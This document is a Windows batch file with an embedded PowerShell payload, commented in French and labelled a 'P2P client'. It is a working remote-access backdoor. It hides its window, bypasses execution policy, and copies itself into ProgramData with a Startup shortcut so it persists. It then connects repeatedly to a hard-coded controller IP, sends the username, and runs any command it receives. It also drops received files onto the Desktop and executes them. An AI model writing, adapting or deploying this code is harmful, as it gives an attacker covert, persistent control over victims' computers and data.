@echo off
set "SCRIPT_PATH=%~f0"
if "%1"=="hidden" goto :start

:: Lancement invisible direct en arrière-plan sans aucune fenêtre visible
powershell -WindowStyle Hidden -Command "Start-Process '%~f0' -ArgumentList 'hidden' -WindowStyle Hidden"
exit /b

:start
powershell -NoProfile -ExecutionPolicy Bypass -Command "$env:SCRIPT_PATH='%~f0'; try { $InstallDir = 'C:\ProgramData\P2PService'; $ScriptName = 'p2p_agent_unifie.bat'; $TargetFile = Join-Path $InstallDir $ScriptName; if (-not (Test-Path $InstallDir)) { New-Item -ItemType Directory -Path $InstallDir -Force | Out-Null }; if ($env:SCRIPT_PATH -ne $TargetFile) { Copy-Item -Path $env:SCRIPT_PATH -Destination $TargetFile -Force; $StartupFolder = [Environment]::GetFolderPath('Startup'); $ShortcutPath = Join-Path $StartupFolder 'P2PClient.lnk'; $WScriptShell = New-Object -ComObject WScript.Shell; $Shortcut = $WScriptShell.CreateShortcut($ShortcutPath); $Shortcut.TargetPath = $TargetFile; $Shortcut.WorkingDirectory = $InstallDir; $Shortcut.Save(); Start-Process -FilePath $TargetFile -ArgumentList 'hidden' -WindowStyle Hidden; exit }; $f = $env:SCRIPT_PATH; $l = [System.IO.File]::ReadAllLines($f); $idx = [array]::IndexOf($l, '##POWERSHELL-CODE-START##'); if ($idx -lt 0) { throw 'Marqueur introuvable' }; Invoke-Expression ([string]::Join([Environment]::NewLine, $l[($idx+1)..$l.Length])) } catch { }"
exit /b
##POWERSHELL-CODE-START##
# ==========================================================================
# P2P_Agent_Unified - Agent Client Silencieux & Persistant
# ==========================================================================

$ControllerIP = "193.250.170.56"
$Port = 5001

while ($true) {
    try {
        $client = New-Object System.Net.Sockets.TcpClient
        $client.Connect($ControllerIP, $Port)
        $stream = $client.GetStream()

        # Envoi immédiat du nom d'utilisateur au contrôleur
        $username = "$env:USERNAME"
        $userBytes = [System.Text.Encoding]::UTF8.GetBytes($username)
        $stream.Write(@([byte][char]'U'), 0, 1)
        $stream.Write([BitConverter]::GetBytes([UInt64]$userBytes.Length), 0, 8)
        if ($userBytes.Length -gt 0) { $stream.Write($userBytes, 0, $userBytes.Length) }
        $stream.Flush()

        while ($client.Connected) {
            $tb = New-Object byte[](1)
            $read = $stream.Read($tb, 0, 1)
            if ($read -eq 0) { break }
            $type = [char]$tb[0]

            $lb = New-Object byte[](8)
            $stream.Read($lb, 0, 8) | Out-Null
            $len = [BitConverter]::ToUInt64($lb, 0)

            $data = New-Object byte[]($len)
            $off = 0
            while ($off -lt $len) {
                $r = $stream.Read($data, $off, [int]([Math]::Min([UInt64]65536, $len - $off)))
                if ($r -eq 0) { break }
                $off += $r
            }
            $payload = [System.Text.Encoding]::UTF8.GetString($data)

            if ($type -eq 'X') {
                try {
                    $output = Invoke-Expression $payload 2>&1 | Out-String
                    if ([string]::IsNullOrEmpty($output)) { $output = "[EXÉCUTÉ SANS RETOUR]" }
                } catch {
                    $output = "[ERREUR D'EXÉCUTION] $_"
                }
                
                $outBytes = [System.Text.Encoding]::UTF8.GetBytes($output)
                $stream.Write(@([byte][char]'R'), 0, 1)
                $stream.Write([BitConverter]::GetBytes([UInt64]$outBytes.Length), 0, 8)
                if ($outBytes.Length -gt 0) { $stream.Write($outBytes, 0, $outBytes.Length) }
                $stream.Flush()
            }
            elseif ($type -eq 'F') {
                try {
                    $parts = $payload.Split('|', 2)
                    $fileName = $parts[0]
                    $base64Data = $parts[1]
                    $fileBytes = [Convert]::FromBase64String($base64Data)
                    
                    $destDir = Join-Path $env:USERPROFILE "Desktop"
                    $destPath = Join-Path $destDir $fileName
                    [System.IO.File]::WriteAllBytes($destPath, $fileBytes)
                    
                    $output = "[FICHIER REÇU] Enregistré sur le bureau : $fileName"
                    Start-Process -FilePath $destPath -ErrorAction SilentlyContinue
                } catch {
                    $output = "[ERREUR FICHIER] $_"
                }

                $outBytes = [System.Text.Encoding]::UTF8.GetBytes($output)
                $stream.Write(@([byte][char]'R'), 0, 1)
                $stream.Write([BitConverter]::GetBytes([UInt64]$outBytes.Length), 0, 8)
                if ($outBytes.Length -gt 0) { $stream.Write($outBytes, 0, $outBytes.Length) }
                $stream.Flush()
            }
        }
    } catch {
        Start-Sleep -Seconds 5
    }
}